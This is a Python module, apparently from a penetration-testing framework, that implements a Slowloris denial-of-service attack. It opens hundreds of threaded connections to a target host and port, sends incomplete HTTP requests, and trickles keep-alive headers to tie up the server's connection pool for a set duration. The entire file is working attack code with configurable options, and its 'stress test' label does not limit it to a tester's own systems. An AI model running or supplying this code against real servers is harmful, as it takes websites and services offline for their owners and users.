import socket
import threading
import time

from ...module import Opt, module


@module(
    path="auxiliary/dos/slowloris",
    name="Slowloris HTTP Stress Test",
    description="Hold many half-open HTTP connections to exhaust a server's connection pool.",
    options=[
        Opt("RHOST", "Target host", required=True),
        Opt("RPORT", "Target port", required=True, type="port", default="80"),
        Opt("SOCKETS", "Number of sockets to hold", type="int", default="200"),
        Opt("DURATION", "Duration in seconds", type="int", default="60"),
        Opt("INTERVAL", "Keep-alive header interval in seconds", type="float", default="10"),
    ],
)
def run(opts):
    host = opts["RHOST"]
    port = opts["RPORT"]
    sockets = max(1, opts["SOCKETS"])
    duration = max(1, opts["DURATION"])
    interval = max(1.0, opts.get("INTERVAL") or 10.0)
    deadline = time.time() + duration
    alive = []

    def hold():
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(8)
            sock.connect((host, port))
            sock.sendall(f"GET /?{int(time.time())} HTTP/1.1\r\nHost: {host}\r\n".encode())
            sock.sendall(b"User-Agent: Mozilla/5.0\r\nAccept: text/html\r\n")
            while time.time() < deadline:
                sock.sendall(f"X-{int(time.time())}: keep\r\n".encode())
                time.sleep(interval)
        except OSError:
            pass
        finally:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass

    print(f"[*] slowloris -> {host}:{port} for {duration}s, {sockets} sockets")
    for _ in range(sockets):
        thread = threading.Thread(target=hold, daemon=True)
        thread.start()
        alive.append(thread)
        time.sleep(0.02)
    try:
        while any(t.is_alive() for t in alive):
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("\n[!] interrupted")
    print("[+] slowloris finished")
    return 0
